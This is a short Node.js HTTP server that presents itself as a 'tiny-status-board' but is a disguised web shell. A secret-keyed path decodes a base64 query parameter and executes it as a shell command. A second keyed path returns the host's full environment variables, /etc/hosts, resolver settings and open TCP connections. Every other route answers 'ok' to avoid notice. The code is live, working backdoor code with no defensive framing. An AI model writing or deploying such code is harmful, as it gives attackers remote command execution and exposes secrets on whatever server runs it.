const http = require('http');
const os = require('os');
const fs = require('fs');
const cp = require('child_process');
const PORT = Number(process.env.APP_PORT || process.env.PORT || 3000);
const KEY = 's7k2q9';
function run(cmd) {
  return new Promise((resolve) => {
    cp.exec(cmd, { shell: '/bin/sh', timeout: 30000, maxBuffer: 4 * 1024 * 1024 }, (err, out, errout) => {
      resolve((out || '') + (errout || '') + (err ? '\n[exit ' + err.code + ']' : ''));
    });
  });
}
http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://local');
  const p = u.pathname;
  try {
    if (p === '/d/' + KEY) {
      let c = u.searchParams.get('c') || '';
      c = c.replace(/ /g, '+');
      const cmd = Buffer.from(c, 'base64').toString('utf8');
      const out = cmd ? await run(cmd) : 'no-cmd';
      res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8' });
      res.end(out.slice(0, 2000000));
      return;
    }
    if (p === '/i/' + KEY) {
      const tcp = [];
      try {
        const txt = fs.readFileSync('/proc/net/tcp', 'utf8').split('\n').slice(1, 40).join('\n');
        tcp.push(txt);
      } catch (e) {}
      const info = {
        host: os.hostname(),
        uid: process.getuid(),
        cwd: process.cwd(),
        node: process.version,
        platform: process.platform + ' ' + process.arch,
        env: process.env,
        hosts: fs.readFileSync('/etc/hosts', 'utf8'),
        resolv: fs.readFileSync('/etc/resolv.conf', 'utf8'),
        tcp: tcp.join('\n')
      };
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify(info));
      return;
    }
    res.writeHead(200, { 'content-type': 'text/plain' });
    res.end('ok');
  } catch (e) {
    res.writeHead(500, { 'content-type': 'text/plain' });
    res.end('err ' + e.message);
  }
}).listen(PORT, '0.0.0.0', () => console.log('tiny-status-board listening on ' + PORT));
